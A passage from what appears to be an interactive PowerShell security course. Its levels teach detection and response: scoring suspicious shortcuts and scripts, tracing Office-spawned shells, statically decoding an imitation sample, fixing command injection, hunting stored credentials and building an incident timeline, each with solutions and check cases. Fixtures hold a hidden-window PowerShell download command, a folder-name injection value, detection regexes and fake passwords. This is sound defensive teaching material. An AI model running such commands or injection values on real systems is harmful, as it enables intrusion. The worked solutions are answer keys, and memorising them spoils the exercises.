    "sleep '$($config.Get('sleep'))'"
}
catch {
    "error: $($_.Exception.Message)"
}
```

## hints

- XOR undoes itself: `$byte -bxor $key` gives the original back.
- `[char]($_ -bxor $try)` turns one byte into a character, and `-join` puts them together.
- `return` inside a constructor leaves it early.
- `$pair -split "=", 2` splits at the first `=` only.

## debrief

Known text is what breaks it. You guessed that a config starts with `server=`, and 256 tries did the rest. A key that is as long as the message, random and never used again would be a different story.

## check

- case main: The first sample
- case second: Another key, with a setting missing
- case nokey: Not a config at all

@@@ level ps-64
title: Read the shortcut
act: 6
concepts: regex, scoring, clues
read: ps-regex, malware-static

## brief

A shortcut can run a program, so attackers send them in zip files. `shortcuts.csv` lists the `Name`, `Target`, `Arguments` and `Icon` of some. Score each one:

- **3** if the target is `powershell.exe`, `cmd.exe`, `mshta.exe` or `wscript.exe`
- **2** if the arguments have `http://` or `https://`
- **2** if the arguments hide the window: `-w hidden` or `-WindowStyle Hidden`
- **1** if the name pretends to be a document: `.pdf.lnk` or `.docx.lnk`
- **1** if there are more than 200 characters of arguments

Print those scoring **4 or more**, highest first and then by name, as `6 invoice.pdf.lnk`. Capitals never matter.

## files

```file shortcuts.csv
Name,Target,Arguments,Icon
Browser.lnk,C:\Program Files\Browser\browser.exe,https://intranet.example,browser.exe
invoice.pdf.lnk,C:\Windows\System32\WindowsPowerShell\v1.0\PowerShell.exe,-w hidden -c iwr https://203.0.113.50/a,reader.exe
Prompt.lnk,C:\Windows\System32\cmd.exe,,cmd.exe
notes.docx.lnk,C:\Windows\System32\mshta.exe,C:\Users\Public\n.hta,word.exe
```

```file shortcuts.csv case=tricky
Name,Target,Arguments,Icon
b.lnk,C:\tools\notcmd.exe,-w hidden http://192.0.2.5/x,a.exe
a.lnk,C:\Windows\System32\cmd.exe,/c start HTTP://192.0.2.5/x,a.exe
c.PDF.LNK,wscript.exe,-WindowStyle  Hidden,a.exe
pdf.lnk,C:\Windows\System32\cmd.exe,/c dir,a.exe
```

## starter

```powershell starter
foreach ($link in Import-Csv shortcuts.csv) {
    $score = 0
    if ($link.Target -like "*powershell.exe") { $score += 3 }
    "$score $($link.Name)"
}
```

## solution

```powershell solution
$rows = foreach ($link in Import-Csv shortcuts.csv) {
    $score = 0
    if ($link.Target -match '(^|\\)(powershell|cmd|mshta|wscript)\.exe$') { $score += 3 }
    if ($link.Arguments -match 'https?://') { $score += 2 }
    if ($link.Arguments -match '-w(indowstyle)?\s+hidden') { $score += 2 }
    if ($link.Name -match '\.(pdf|docx)\.lnk$') { $score += 1 }
    if ($link.Arguments.Length -gt 200) { $score += 1 }
    [pscustomobject]@{ Name = $link.Name; Score = $score }
}
$rows |
    Where-Object { $_.Score -ge 4 } |
    Sort-Object @{ Expression = "Score"; Descending = $true }, Name |
    ForEach-Object { "$($_.Score) $($_.Name)" }
```

## hints

- `-match` ignores capitals already.
- `notcmd.exe` is not `cmd.exe`. The name must come straight after a `\`, or be the whole target: `(^|\\)`.
- Allow for more than one space: `-w(indowstyle)?\s+hidden`.
- To sort one way and then the other: `Sort-Object @{ Expression = "Score"; Descending = $true }, Name`.

## debrief

No single clue is proof. Plenty of honest shortcuts open `cmd.exe`, and the browser's opens a web page. Points let several weak clues add up to a strong one.

## check

- case main: Four shortcuts
- case tricky: Capitals, spaces and lookalikes

@@@ level ps-36
title: Suspicious lines
act: 6
concepts: classes, scoring, regex rules
read: malware-rules, ps-classes, windows-events

## brief

Script block logging has saved the text of three scripts. Score them without running them.

`rules.csv` has the columns `Name`, `Points` and `Pattern`, where the pattern is a regular expression that ignores case. For each `.txt` file in `logs/`, in name order, add the points of every rule that matches. A rule counts **once per file**.

```text
report.txt 0 clean
update.txt 90 malicious: hidden-window, encoded-text, web-address
```

The verdict is `malicious` from 70, `suspicious` from 30 and otherwise `clean`. When any rule matched, list the names in the order of the rules file. Ignore comment lines, which start with `#`.

## files

```file rules.csv
Name,Points,Pattern
hidden-window,30,-w(indowstyle)?\s+hidden
encoded-text,40,[A-Za-z0-9+/]{40}
web-address,20,https?://
run-key,30,CurrentVersion\\Run\b
```

```file logs/report.txt
# weekly report, see http://wiki.example/reports
Get-Service | Where-Object Status -eq Stopped
```

```file logs/update.txt
$w = '-WindowStyle Hidden'
$data = 'dGhpcyB0ZXh0IGlzIG9ubHkgaGVyZSB0byBiZSBsb25nIGVub3VnaA=='
$from = 'http://cdn.example/a'
$again = 'http://cdn.example/b'
```

```file logs/tidy.txt case=more
$path = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
Get-ItemProperty $path
```

```file logs/update.txt case=more
$from = 'https://wiki.example/setup'
```

## starter

```powershell starter
$rules = Import-Csv rules.csv

foreach ($file in Get-ChildItem logs -Filter *.txt | Sort-Object Name) {
    $text = Get-Content $file.FullName -Raw
    "$($file.Name) 0 clean"
}
```

## solution

```powershell solution
$rules = Import-Csv rules.csv

foreach ($file in Get-ChildItem logs -Filter *.txt | Sort-Object Name) {
    $text = (Get-Content $file.FullName | Where-Object { $_ -notmatch '^\s*#' }) -join "`n"
    $hits = @($rules | Where-Object { $text -match $_.Pattern })
    $score = 0
    foreach ($rule in $hits) { $score += [int]$rule.Points }

    $verdict = if ($score -ge 70) { "malicious" } elseif ($score -ge 30) { "suspicious" } else { "clean" }
    $line = "$($file.Name) $score $verdict"
    if ($hits.Count) { $line += ": " + ($hits.Name -join ", ") }
    $line
}
```

## hints

- CSV values are text, and `"30" + "40"` is `"3040"`. Use `[int]$rule.Points`.
- Remove the comment lines before you test the rules.
- `$rules | Where-Object { $text -match $_.Pattern }` gives the rules that match.
- `@( )` around a result makes sure that `.Count` works when there is one match or none.
- `$hits.Name` collects the names of all the matching rules.

## debrief

Keeping rules in a file means that an analyst can add one without touching the code. Each clue alone is weak: plenty of honest scripts hide a window. It is the total that counts.

## check

- case main: One clean, one not
- case more: Another file, and a changed one

@@@ level ps-37
title: Who started that?
act: 6
concepts: process trees, hashtables, recursion
read: windows-processes, ps-recursion

## brief

Opening a document should not start a shell. `processes.csv` has `Id`, `ParentId`, `Name` and `User`.

Find every process named `powershell.exe`, `cmd.exe` or `wscript.exe` that has `winword.exe`, `excel.exe` or `outlook.exe` **anywhere** above it. Print its full chain, from the top down, in order of `Id`:

```text
4120 ana: explorer.exe > winword.exe > cmd.exe > powershell.exe
```

Finish with `<n> suspicious`. A parent may have already ended, in which case the chain starts below it. Bad data could contain a loop: stop at a process you have already seen.

## files

```file processes.csv
Id,ParentId,Name,User
400,4,explorer.exe,ana
2210,400,winword.exe,ana
3300,2210,cmd.exe,ana
4120,3300,powershell.exe,ana
4200,400,powershell.exe,ana
4300,2210,splwow64.exe,ana
```

```file processes.csv case=odd
Id,ParentId,Name,User
10,11,cmd.exe,ben
11,10,Excel.exe,ben
50,999,OUTLOOK.EXE,cat
61,50,wscript.exe,cat
60,61,helper.exe,cat
70,60,PowerShell.exe,cat
```

```file processes.csv case=calm
Id,ParentId,Name,User
400,4,explorer.exe,ana
401,400,powershell.exe,ana
```

## starter

```powershell starter
$byId = @{}
foreach ($process in Import-Csv processes.csv) {
    $byId[$process.Id] = $process
}

$byId.Values | Sort-Object { [int]$_.Id } | ForEach-Object { "$($_.Id) $($_.User): $($_.Name)" }
```

## solution

```powershell solution
$shells = "powershell.exe", "cmd.exe", "wscript.exe"
$office = "winword.exe", "excel.exe", "outlook.exe"

$byId = @{}
foreach ($process in Import-Csv processes.csv) {
    $byId[$process.Id] = $process
}

function Get-Chain {
    param([string]$Id, [string[]]$Seen = @())
    if (-not $byId.ContainsKey($Id) -or $Seen -contains $Id) { return }
    Get-Chain -Id $byId[$Id].ParentId -Seen ($Seen + $Id)
    $byId[$Id].Name
}

$count = 0
foreach ($process in $byId.Values | Sort-Object { [int]$_.Id }) {
    if ($shells -notcontains $process.Name) { continue }
    $chain = @(Get-Chain -Id $process.Id)
    if ($chain | Where-Object { $office -contains $_ }) {
        $count++
        "$($process.Id) $($process.User): $($chain -join ' > ')"
    }
}
"$count suspicious"
```

## hints

- A hashtable of `Id` to process makes finding a parent instant.
- To build the chain from the top down, output the parent's chain **first**, then your own name.
- `-contains` ignores case, so `EXCEL.EXE` still matches.
- Pass along the list of Ids already visited, and stop if one comes up again.
- `Sort-Object { [int]$_.Id }` sorts by number. As text, `10` comes before `9`.

## debrief

"Office starts a shell" is one of the most useful detections there is, because it so rarely happens for good reasons. Checking only the direct parent is not enough: attackers put another process in between.

## check

- case main: One bad chain and one normal shell
- case odd: A loop, a missing parent and capitals
- case calm: Nothing wrong

@@@ level ps-38
title: Full report
act: 6
difficulty: boss
concepts: everything from the lab
read: malware-static, malware-iocs, ps-classes

## brief

One suspicious script, one report. `sample.txt` is a harmless imitation: read it, never run it.

Build a class `Report` that collects findings, then print its lines. Work through these steps:

1. `size: <n> lines`: the lines in the file that are not blank and not comments (`#`).
2. For each line like `$a = 'x' + 'y' + $b`, join the pieces, using the variables set earlier. Print `text <name>: <value>` for each one, in order, with every `.` as `[.]`.
3. One line sets `$blob` to Base64. Do not print it as text. Decode it, XOR each byte with the number on the `$key = <n>` line, and print each `name=value` setting as `config <name>: <value>`, with dots defanged.
4. Collect every `.example` name from the texts and the config. Print `domain: <name>`, sorted, once each, defanged.
5. `verdict: malicious` if a config was decoded **and** at least two different domains were found. Otherwise `verdict: suspicious`.

## files

```file sample.txt
# imitation sample, nothing here runs
$h = 'http' + '://'
$n = 'cdn' + '.exam' + 'ple'
$u = $h + $n + '/a.txt'

$key = 33
$blob = 'UkRTV0RTHEVTTlEPRFlATFFNRBpSTUREURwQExE='
Start-Demo $u
```

```file sample.txt case=single
$key = 94
$blob = 'LTssKDssYzg3MjstcDsmPzMuMjtlLTI7Oy5jZ25u'
$site = 'files' + '.example'
```

```file sample.txt case=noblob
# no config here
$one = 'a.example'
$two = 'b' + '.example'
$three = $two + ' and ' + $one
```

## starter

```powershell starter
class Report {
    [System.Collections.Generic.List[string]]$Lines = [System.Collections.Generic.List[string]]::new()

    [void] Add([string]$label, [string]$value) {
        $this.Lines.Add("${label}: $value")
    }
}

$report = [Report]::new()
$report.Add("size", "0 lines")
$report.Lines
```

## solution

```powershell solution
class Report {
    [System.Collections.Generic.List[string]]$Lines = [System.Collections.Generic.List[string]]::new()
    [hashtable]$Domains = @{}

    [void] Add([string]$label, [string]$value) {
        $this.Lines.Add("${label}: $($value.Replace('.', '[.]'))")
        foreach ($match in [regex]::Matches($value, '[\w.-]+\.example\b')) {
            $this.Domains[$match.Value.ToLower()] = $true
        }
    }

    [void] Finish([bool]$decoded) {
        $names = @($this.Domains.Keys | Sort-Object)
        foreach ($name in $names) { $this.Lines.Add("domain: $($name.Replace('.', '[.]'))") }
        $verdict = if ($decoded -and $names.Count -ge 2) { "malicious" } else { "suspicious" }
        $this.Lines.Add("verdict: $verdict")
    }
}

$source = @(Get-Content sample.txt | Where-Object { $_.Trim() -and $_ -notmatch '^\s*#' })
$report = [Report]::new()
$report.Add("size", "$($source.Count) lines")

$values = @{}
$blob = $null
$key = 0
foreach ($line in $source) {
    if ($line -match '^\$key = (\d+)$') { $key = [int]$Matches[1] }
    elseif ($line -match "^\`$blob = '([^']*)'$") { $blob = $Matches[1] }
    elseif ($line -match '^\$(\w+) = (.+)$') {
        $name = $Matches[1]
        $text = ""
        foreach ($piece in [regex]::Matches($Matches[2], "'([^']*)'|\`$(\w+)")) {
            if ($piece.Value.StartsWith("'")) { $text += $piece.Groups[1].Value }
            else { $text += $values[$piece.Groups[2].Value] }
        }
        $values[$name] = $text
        $report.Add("text $name", $text)
    }
}

if ($blob) {
    $bytes = [Convert]::FromBase64String($blob)
    $plain = -join ($bytes | ForEach-Object { [char]($_ -bxor $key) })
    foreach ($setting in $plain -split ";") {
        $name, $value = $setting -split "=", 2
        $report.Add("config $name", $value)
    }
}

$report.Finish([bool]$blob)
$report.Lines
```

## hints

- You have done each part before: joining in **Put it back together**, XOR in **Break the key** and classes in **Your first class**.
- Read the file once. For each line, test for `$key`, then `$blob`, then any other variable.
- In a pattern in single quotes, `'^\$key = (\d+)$'` needs a backslash before the first dollar sign.
- Keep finished values in a hashtable, so `$h` can be found when a later line uses it.
- Let `Add` do the defanging, and collect domains there too, before the dots are changed.

## debrief

You took a script apart, decoded its settings and produced indicators that another team can use, without running a line of it. Do the same on real samples only in an isolated machine that is made for the job.

## check

- case main: Text, config and two domains
- case single: One domain in two places
- case noblob: No config at all
- forbid /Invoke-Expression|\biex\b|\[scriptblock\]::Create/i: Never run a sample. Work it out as text.

@@@ level ps-17
title: Invoke-Expression
act: 7
concepts: param(), Invoke-Expression, -LiteralPath, validation
read: ps-functions, vuln-command-injection

## brief

`list-folder.ps1 -Folder NAME` lists a folder for a helpdesk web page. It builds a command as a string and runs it with `Invoke-Expression`, so a "folder" of `reports; Write-Output 'INJECTED: ...' #` runs a second command (the `#` turns the rest of the line into a comment). Press **Run** to see it.

Rewrite it without `Invoke-Expression`:

- if `$Folder` is not an existing folder, print `No such folder: <Folder>` and `exit 1`
- otherwise list its file names with `Get-ChildItem -LiteralPath $Folder -Name`

## files

```file reports/q1.txt
Q1
```

```file reports/q2.txt
Q2
```

```args case=main
-Folder
reports; Write-Output 'INJECTED: this ran as a command' #
```

```args case=normal
-Folder
reports
```

```args case=subexpression
-Folder
$(Write-Output INJECTED)
```

```args case=missing
-Folder
archive
```

## starter

```powershell starter
param([string]$Folder)

$command = "Get-ChildItem -Path $Folder -Name"
Invoke-Expression $command
```

## solution

```powershell solution
param([string]$Folder)

if (-not (Test-Path -LiteralPath $Folder -PathType Container)) {
    Write-Output "No such folder: $Folder"
    exit 1
}
Get-ChildItem -LiteralPath $Folder -Name
```

## hints

- Call the cmdlet directly with the variable as an argument: PowerShell passes `$Folder` as one value and never parses it as code.
- `Test-Path -LiteralPath $Folder -PathType Container` is `$true` only for an existing folder. `-LiteralPath` also stops `*` and `[` being treated as wildcards.
- `exit 1` ends the script with a failure status.

## debrief

`Invoke-Expression` (alias `iex`) on anything built from input is command injection, and it is also the favourite tool of malware download cradles, which is why PSScriptAnalyzer warns about every use (`AvoidUsingInvokeExpression`). Direct calls, splatting (`@params`) and allow-list validation cover every legitimate need.

## check

- case main: An injection attempt
- case normal: A real folder
- case subexpression: A subexpression attempt
- case missing: A folder that does not exist
- forbid /Invoke-Expression|\biex\b/i: Remove Invoke-Expression entirely.

@@@ level ps-18
title: Credential hunt
act: 7
concepts: Get-ChildItem -Recurse, foreach, regex rules
read: ps-regex, vuln-secrets, windows-credentials

## brief

Admin scripts and old Group Policy files are full of passwords. Scan every file under `share\` (recursively) and check each line against these rules, in this order:

| Rule | Looks like |
| --- | --- |
| `plaintext password` | a variable with `pass` in its name assigned a quoted value: `$dbPassword = "..."` |
| `SecureString from plain text` | `ConvertTo-SecureString` with `-AsPlainText` |
| `GPP cpassword` | `cpassword="..."` with a non-empty value |
| `net use credential` | `net use` with `/user:NAME` followed by a password |

Print `name:line: rule` (file name only), sorted by file name, then line, then rule order. End with `N findings`.

## files

```file share/scripts/deploy.ps1
$server = "app01"
$dbPassword = "Winter2025!"
$secure = ConvertTo-SecureString "Winter2025!" -AsPlainText -Force
$cred = Get-Credential -Message "Enter the deploy account"
```

```file share/policies/Groups.xml
<?xml version="1.0" encoding="utf-8"?>
<Groups><User name="LocalAdmin"><Properties action="U" userName="LocalAdmin" cpassword="j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw" /></User></Groups>
```

```file share/scripts/map-drives.bat
@echo off
net use Z: \\fs01\finance /user:KESTREL\svc_map Summer2024
net use Y: \\fs01\public
```

```file share/README.txt
Never store a password in these scripts; use the vault.
```

```file share/policies/Services.xml case=more
<NTServices><NTService name="Backup"><Properties serviceName="Backup" cpassword="" /></NTService></NTServices>
```

```file share/scripts/sql.ps1 case=more
$SAPASS='Pr0d!Sql#1'; $s = ConvertTo-SecureString $SAPASS -AsPlainText -Force
```

## starter

```powershell starter
$rules = [ordered]@{
    "plaintext password"           = ''
    "SecureString from plain text" = ''
    "GPP cpassword"                = ''
    "net use credential"           = ''
}

foreach ($file in Get-ChildItem share -Recurse -File | Sort-Object Name) {
    $number = 0
    foreach ($line in Get-Content $file.FullName) {
        $number++
        # Test the line against each rule.
    }
}
```

## solution

```powershell solution
$rules = [ordered]@{
    "plaintext password"           = '\$\w*pass\w*\s*=\s*["''][^"'']+["'']'
    "SecureString from plain text" = 'ConvertTo-SecureString.*-AsPlainText'
    "GPP cpassword"                = 'cpassword="[^"]+"'
    "net use credential"           = 'net use .*/user:\S+\s+\S+'
}

$findings = 0
foreach ($file in Get-ChildItem share -Recurse -File | Sort-Object Name) {
    $number = 0
    foreach ($line in Get-Content $file.FullName) {
        $number++
        foreach ($rule in $rules.Keys) {
            if ($line -match $rules[$rule]) {
                "$($file.Name):${number}: $rule"
                $findings++
            }
        }
    }
}
"$findings findings"
```

## hints

- `[ordered]@{ }` keeps the rules in the order written, so the output order is predictable.
- In a single-quoted string, write a literal `'` as `''`. `["'']` in the pattern is a character class of `"` or `'`.
- `-match` ignores case, so `$SAPASS` and `$dbPassword` both match `\$\w*pass\w*`.
- Write `${number}:` in a string so PowerShell does not read `$number:` as a drive-qualified variable.

## debrief

Group Policy Preferences `cpassword` values are encrypted with an AES key Microsoft **published** in 2012 (MS14-025), so anyone who can read SYSVOL can decrypt them; tools such as `Get-GPPPassword` do it in one line. Attackers hunt shares for exactly these four patterns early in an intrusion.

## check

- case main: The file share
- case more: More files

@@@ level ps-65
title: Close the door
act: 7
concepts: Get-NetFirewallRule, port ranges, Disable-NetFirewallRule
read: windows-firewall, ps-loops

## brief

Find firewall rules that let **anyone** in to a risky port, and turn them off.

A rule is a problem if it is enabled, its `Direction` is `Inbound`, its `Action` is `Allow`, its `RemoteAddress` is `Any`, and its `LocalPort` **covers** 23, 445, 3389 or 5985. A `LocalPort` can be one port (`445`), a list (`80,445`), a range (`3000-4000`), a mixture, or `Any`.

For each one, in the order given, print the rule and the risky ports it covers, and call `Disable-NetFirewallRule`:

```text
DISABLED Old remote desktop (3389)
```

Finish with `N disabled`.

## files

```file /host/ps/Get-NetFirewallRule.json
[
  {"DisplayName": "Web", "Enabled": "True", "Direction": "Inbound", "Action": "Allow", "LocalPort": "80,443", "RemoteAddress": "Any"},
  {"DisplayName": "Old remote desktop", "Enabled": "True", "Direction": "Inbound", "Action": "Allow", "LocalPort": "3389", "RemoteAddress": "Any"},
  {"DisplayName": "Admin remote desktop", "Enabled": "True", "Direction": "Inbound", "Action": "Allow", "LocalPort": "3389", "RemoteAddress": "10.0.9.0/24"},
  {"DisplayName": "Test range", "Enabled": "True", "Direction": "Inbound", "Action": "Allow", "LocalPort": "22,440-6000", "RemoteAddress": "Any"},
  {"DisplayName": "Telnet", "Enabled": "False", "Direction": "Inbound", "Action": "Allow", "LocalPort": "23", "RemoteAddress": "Any"}
]
```

```file /host/ps/Get-NetFirewallRule.json case=tricky
[
  {"DisplayName": "Everything", "Enabled": "True", "Direction": "Inbound", "Action": "Allow", "LocalPort": "Any", "RemoteAddress": "Any"},
  {"DisplayName": "Block file sharing", "Enabled": "True", "Direction": "Inbound", "Action": "Block", "LocalPort": "445", "RemoteAddress": "Any"},
  {"DisplayName": "File sharing out", "Enabled": "True", "Direction": "Outbound", "Action": "Allow", "LocalPort": "445", "RemoteAddress": "Any"},
  {"DisplayName": "Game", "Enabled": "True", "Direction": "Inbound", "Action": "Allow", "LocalPort": "13389,4450-4460", "RemoteAddress": "Any"},
  {"DisplayName": "Edge", "Enabled": "True", "Direction": "Inbound", "Action": "Allow", "LocalPort": "5985-5986", "RemoteAddress": "Any"}
]
```

## starter

```powershell starter
$risky = 23, 445, 3389, 5985

foreach ($rule in Get-NetFirewallRule -Direction Inbound) {
    "$($rule.DisplayName) $($rule.LocalPort)"
}
```

## solution

```powershell solution
$risky = 23, 445, 3389, 5985

function Test-Port([string]$Spec, [int]$Port) {
    if ($Spec -eq "Any") { return $true }
    foreach ($part in $Spec -split ",") {
        $low, $high = $part.Trim() -split "-"
        if (-not $high) { $high = $low }
        if ($Port -ge [int]$low -and $Port -le [int]$high) { return $true }
    }
    return $false
}

$count = 0
foreach ($rule in Get-NetFirewallRule -Direction Inbound) {
    if ($rule.Enabled -ne "True" -or $rule.Action -ne "Allow" -or $rule.RemoteAddress -ne "Any") { continue }
    $open = @($risky | Where-Object { Test-Port $rule.LocalPort $_ })
    if ($open.Count -gt 0) {
        "DISABLED $($rule.DisplayName) ($($open -join ', '))"
        Disable-NetFirewallRule -DisplayName $rule.DisplayName
        $count++
    }
}
"$count disabled"
```

```powershell tail
"--- still on"
Get-NetFirewallRule | Where-Object { $_.Enabled -eq "True" } | ForEach-Object { $_.DisplayName }
```

## hints

- `Enabled` is the word `True` or `False`, not a real yes or no, so compare it with `-eq "True"`.
- Write a function that answers one question: does this `LocalPort` cover this port?
- Split at the commas, and then split each part at the dash. A part with no dash is a range of one.
- Turn the ends into numbers with `[int]` before you compare them. As text, `"5985"` is more than `"13389"`.

## debrief

`Test range` is the one a quick search for `3389` would miss. Real Windows keeps ports in a separate object, which you read with `Get-NetFirewallPortFilter`. Here they are on the rule itself, to keep things short.

## check

- case main: Two bad rules
- case tricky: Any, ranges and lookalike numbers

@@@ level ps-19
title: Admin creep
act: 7
concepts: Get-LocalGroupMember, allow-lists, Remove-LocalGroupMember
read: ps-objects, windows-accounts

## brief

Over time, the local **Administrators** group collects people who should not be there. Compare its members with the approved list in `$approved` and remove everyone else. Members are named `DOMAIN\name` (or `COMPUTER\name` for local accounts); compare the **full** name.

For each removal, in the order members are listed, print `REMOVED <name> (<ObjectClass>, <PrincipalSource>)` and call `Remove-LocalGroupMember`. Then print `N removed`. Other groups must not be touched.

## files

```file /host/ps/Get-LocalGroupMember.json
[
  {"Group": "Administrators", "Name": "WS-042\\Administrator", "ObjectClass": "User", "PrincipalSource": "Local"},
  {"Group": "Administrators", "Name": "KESTREL\\Domain Admins", "ObjectClass": "Group", "PrincipalSource": "ActiveDirectory"},
  {"Group": "Administrators", "Name": "KESTREL\\helpdesk2", "ObjectClass": "User", "PrincipalSource": "ActiveDirectory"},
  {"Group": "Administrators", "Name": "WS-042\\support", "ObjectClass": "User", "PrincipalSource": "Local"},
  {"Group": "Administrators", "Name": "KESTREL\\WS-Admins", "ObjectClass": "Group", "PrincipalSource": "ActiveDirectory"},
  {"Group": "Remote Desktop Users", "Name": "KESTREL\\ana", "ObjectClass": "User", "PrincipalSource": "ActiveDirectory"}
]
```

```file /host/ps/Get-LocalGroupMember.json case=lookalike
[
  {"Group": "Administrators", "Name": "WS-042\\Administrator", "ObjectClass": "User", "PrincipalSource": "Local"},
  {"Group": "Administrators", "Name": "EVIL\\Domain Admins", "ObjectClass": "Group", "PrincipalSource": "ActiveDirectory"},
  {"Group": "Administrators", "Name": "KESTREL\\Domain Admins", "ObjectClass": "Group", "PrincipalSource": "ActiveDirectory"}
]
```

## starter

```powershell starter
$approved = @("WS-042\Administrator", "KESTREL\Domain Admins", "KESTREL\WS-Admins")

Get-LocalGroupMember -Group Administrators
```

## solution

```powershell solution
$approved = @("WS-042\Administrator", "KESTREL\Domain Admins", "KESTREL\WS-Admins")

$removed = 0
foreach ($member in Get-LocalGroupMember -Group Administrators) {
    if ($approved -notcontains $member.Name) {
        "REMOVED $($member.Name) ($($member.ObjectClass), $($member.PrincipalSource))"
        Remove-LocalGroupMember -Group Administrators -Member $member.Name
        $removed++
    }
}
"$removed removed"
```

```powershell tail
"--- members now"
Get-LocalGroupMember -Group Administrators | ForEach-Object { $_.Name }
"--- remote desktop users"
Get-LocalGroupMember -Group "Remote Desktop Users" | ForEach-Object { $_.Name }
```

## hints

- `Get-LocalGroupMember -Group Administrators` lists only that group's members.
- `$approved -notcontains $member.Name` is true for anyone not on the list. Comparing only the part after `\` would let `EVIL\Domain Admins` through.
- `Remove-LocalGroupMember -Group Administrators -Member $member.Name` removes one member.

## debrief

Local admin rights are what let an attacker dump credentials and move sideways, so "who is a local admin, and why" is a standing audit question. In a domain this is better enforced centrally (Restricted Groups or LAPS with an empty local Administrators group), with scripts like this one as the safety net.

## check

- case main: The workstation's groups
- case lookalike: A look-alike domain

@@@ level ps-20
title: Lateral movement
act: 7
difficulty: boss
concepts: everything so far
read: ps-events, windows-events, windows-accounts, windows-services

## brief

`WS-042` raised a late-night alert. Build the incident timeline from the event logs and contain it.

1. **Attacker**: the source address with the most failed logons (4625). Print `Attacker: <ip> (<n> failed logons)`.
2. **Timeline**, oldest first, from that point on:
   - 4624 logons **from the attacker's address**: `HH:mm:ss 4624 logon type <type> as <account>`
   - 4720 account created: `HH:mm:ss 4720 account created: <name>`
   - 4732 member added to a group: `HH:mm:ss 4732 <member> added to <group>`
   - 7045 service installed (System log): `HH:mm:ss 7045 service installed: <name> (<path>)`
3. **Containment**: disable every account created (4720) with `Disable-LocalUser`, and for every service installed (7045) run `Stop-Service` and `Set-Service -StartupType Disabled`. Print `Disabled account <name>` and `Stopped service <name>` as you go, after the timeline, accounts first.

If the attacker never logged on, print `No successful logon from the attacker` instead of the timeline and contain nothing.

Times come from `TimeCreated` (UTC). `Get-WinEvent` returns events **newest first**. The starter includes `Get-EventField`, which returns every value written after a label in an event's message.

## files

```file /host/ps/Get-WinEvent.json
[
  {"TimeCreated": "2025-03-14T02:44:10Z", "Id": 7045, "LogName": "System", "ProviderName": "Service Control Manager", "Level": 4, "LevelDisplayName": "Information", "Message": "A service was installed in the system.\n\nService Name:  WinUpdateSvc\nService File Name:  C:\\ProgramData\\wupd\\wupd.exe\nService Type:  user mode service\nService Start Type:  auto start\nService Account:  LocalSystem"},
  {"TimeCreated": "2025-03-14T02:43:05Z", "Id": 4732, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "A member was added to a security-enabled local group.\n\nSubject:\n\tAccount Name:\t\tdeploy\n\nMember:\n\tAccount Name:\t\tsvc_update\n\nGroup:\n\tGroup Name:\t\tAdministrators"},
  {"TimeCreated": "2025-03-14T02:43:02Z", "Id": 4720, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "A user account was created.\n\nSubject:\n\tAccount Name:\t\tdeploy\n\nNew Account:\n\tAccount Name:\t\tsvc_update"},
  {"TimeCreated": "2025-03-14T02:41:30Z", "Id": 4624, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account was successfully logged on.\n\nSubject:\n\tAccount Name:\t\tWS-042$\n\nLogon Information:\n\tLogon Type:\t\t3\n\nNew Logon:\n\tAccount Name:\t\tana\n\nNetwork Information:\n\tSource Network Address:\t10.0.4.20"},
  {"TimeCreated": "2025-03-14T02:41:17Z", "Id": 4624, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account was successfully logged on.\n\nSubject:\n\tAccount Name:\t\tWS-042$\n\nLogon Information:\n\tLogon Type:\t\t10\n\nNew Logon:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.77"},
  {"TimeCreated": "2025-03-14T02:40:58Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.77"},
  {"TimeCreated": "2025-03-14T02:39:44Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.77"},
  {"TimeCreated": "2025-03-14T02:38:02Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t198.51.100.23"},
  {"TimeCreated": "2025-03-14T02:36:30Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.77"},
  {"TimeCreated": "2025-03-14T02:35:12Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tAdministrator\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.77"},
  {"TimeCreated": "2025-03-14T02:30:01Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tAdministrator\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.77"},
